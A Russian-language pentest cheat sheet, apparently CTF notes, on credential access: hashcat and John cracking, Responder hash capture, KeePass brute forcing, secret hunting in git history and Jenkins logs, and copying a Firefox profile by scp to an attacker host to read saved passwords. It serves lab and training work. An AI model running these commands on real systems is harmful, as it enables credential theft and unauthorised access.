# 3. Credential Access

## Идентификация хэша
```bash
hashid <hash>
```

## hashcat — режимы, реально использованные
| `-m` | Тип хэша |
|---|---|
| `0` | MD5 |
| `20` | MD5(salt.pass) — salted MD5 (найден через public exploit, формат `hash:salt`) |
| `1600` | Apache `apr1` (`$apr1$...`, htpasswd) |
| `5600` | NetNTLMv2 |
| `6900` | конкретный кастомный формат (проверять по `hashid`) |
| `13100` | Kerberoast (TGS-REP, RC4) |
| `16500` | JWT |
| `18200` | AS-REP Roast |

## Генерация словарей

Кастомный словарь по словам с сайта/доков цели (имена, термины компании —
часто основа паролей по умолчанию):
```bash
cewl -d 2 -m 3 --lowercase --with-numbers -e --email_file emails.txt \
  -w cewl_words.txt http://<target>
```
`-d 2` — глубина обхода ссылок, `-m 3` — минимальная длина слова, `-e
--email_file` — заодно вытащить email-адреса со страниц.

Мутации по правилам hashcat (из короткого базового списка — сгенерировать
словарь с капсом/цифрами/спецсимволами в конце и т.п., не перебирая
хэш — просто вывести готовый список паролей):
```bash
hashcat --stdout base.txt -r /usr/share/hashcat/rules/dive.rule > wordlist.txt
```
Полезно, когда найден один реальный пароль/паттерн политики (например
`Summer2024!`) — `dive.rule`/`best64.rule` сгенерируют вариации
(`Summer2025!`, `summer2024!!`, и т.п.) для атаки по другим акаунтам.

Примеры команд:
```bash
hashcat -m 0 -a 0 -O -w 3 hash.txt /usr/share/wordlists/rockyou.txt
hashcat -m 20 hash.txt /usr/share/wordlists/rockyou.txt
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13100 -D 1 hash.txt /usr/share/wordlists/rockyou.txt
hashcat -m 18200 -D 1 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
```
`-D 1` — форсировать CPU-девайс (полезно, если GPU-драйвер не подхватывается
в VM); `RUSTICL_ENABLE=llvmpipe` перед командой — software OpenCL fallback
для окружений без нормального GPU:
```bash
RUSTICL_ENABLE=llvmpipe hashcat -m 13100 -D 1 hash.txt /usr/share/wordlists/rockyou.txt
```

## John the Ripper
```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
john --format=netntlmv2 hash.txt --wordlist=rockyou.txt

# --single — режим мутаций на основе самого хэш-файла (логин/GECOS-поля
# из /etc/passwd-подобного формата) + встроенные правила, без внешнего
# словаря — быстро проверяет "пароль = вариация логина"
john --single --format=raw-md5 hash.txt
```

## PGP/GPG-ключ с паролем
```bash
gpg2john tryhackme.asc > pgp_hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt pgp_hash.txt
```
`gpg2john` конвертирует приватный PGP-ключ (`.asc`/`.gpg`) в формат,
который понимает John — актуально, когда найден зашифрованный приватный
ключ и нужно подобрать passphrase к нему.

## GPG — прямая расшифровка (если passphrase уже известен/пуст)
```bash
gpg --import private.asc
gpg --decrypt backup.pgp
```
Если passphrase неизвестен — сначала `gpg2john` + `john` (см. выше), и
только с подобранным паролем идти сюда.

## Расшифровка найденного зашифрованного конфига (симметричный AES, ключ уже известен)
Если ключ/IV найден в другом месте (исходники, env, decompiled бинарник):
```bash
openssl enc -d -aes-128-ecb -nosalt -nopad \
  -in config.enc -out config.dec \
  -K <hex_key>
```
`-K` — ключ в hex (не пароль); для режимов с IV (`cbc` и т.п.) нужен ещё
`-iv <hex_iv>`. ECB без соли/паддинга — подбирайте режим под то, чем файл
реально был зашифрован (смотреть исходники приложения, если доступны).

## KeePass bruteforce
```bash
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt
python bfkeepass.py -d /path/to/db.kdbx -w /usr/share/wordlists/rockyou.txt
```

## Responder — захват NetNTLM-хэшей в сети
```bash
sudo responder -I tun0 -v
```
Полученный `NTLMv2` ответ → в файл → `hashcat -m 5600` или
`john --format=netntlmv2`.

## Поиск секретов в git-репозиториях и CI
Если найден доступный `.git` (исходники/leftover-репозиторий на сервере
или сам репозиторий проекта) — проверять всю историю коммитов, а не
только текущий код (секреты часто удаляют следующим коммитом, но они
остаются в истории):
```bash
trufflehog git file:///path/to/repo
```
Если доступен CI (Jenkins и т.п.) — логи сборки часто содержат
переданные через env/аргументы секреты:
```bash
curl http://<jenkins-host>/job/<JOB_NAME>/lastBuild/consoleText \
  | grep -i "password\|secret\|token\|credential"
```

## Сохранённые пароли браузера (Firefox)
Профиль Firefox хранит сохранённые логины в зашифрованном виде
(`logins.json` + `key4.db`), но если скопировать весь профиль — его можно
открыть на своей машине и прочитать пароли через сам браузер (не нужно
ломать шифрование вручную, если нет master-пароля):
```bash
# на цели — упаковать профиль (обычно ~/.mozilla/firefox/<profile>/ или
# кастомный путь вроде .firefox/<profile>)
tar -cvf firefox.tgz .firefox

# передать на атакующую машину
scp firefox.tgz kali@<attacker-ip>:

# на атакующей машине — распаковать и открыть ЭТИМ ЖЕ профилем
tar xvf ~/firefox.tgz
firefox --profile .firefox/<profile> --allow-downgrade
```
Дальше — `about:logins` в открывшемся браузере покажет все сохранённые
пары логин/пароль открытым текстом (если профиль не защищён
master-паролем). Альтернатива без GUI — `firefox_decrypt.py` (парсит
`key4.db`/`logins.json` напрямую).

## Стеганография
```bash
steghide info <file.jpg>
steghide extract -sf <file.jpg>
```
Если в извлечённом файле бинарная строка — конвертировать из двоичного в
текст:
```bash
python3 -c "print(''.join(chr(int(b,2)) for b in '<binary string>'.split()))"
```

## Общий воркфлоу подбора креды → доступ
1. Найти хэш/креды (конфиг на шаре, steg, dump БД, sniffing).
2. `hashid` → определить тип → подобрать правильный `-m` для hashcat.
3. Если словарь не взял — пробовать `rockyou.txt`, кастомные списки
   (например, список паролей, сгенерированный самим приложением/CTF).
4. Проверить креды везде, где возможно: SMB (`nxc smb ... --shares`), SSH,
   RDP (`xfreerdp`), веб-панель, WinRM (`evil-winrm`).
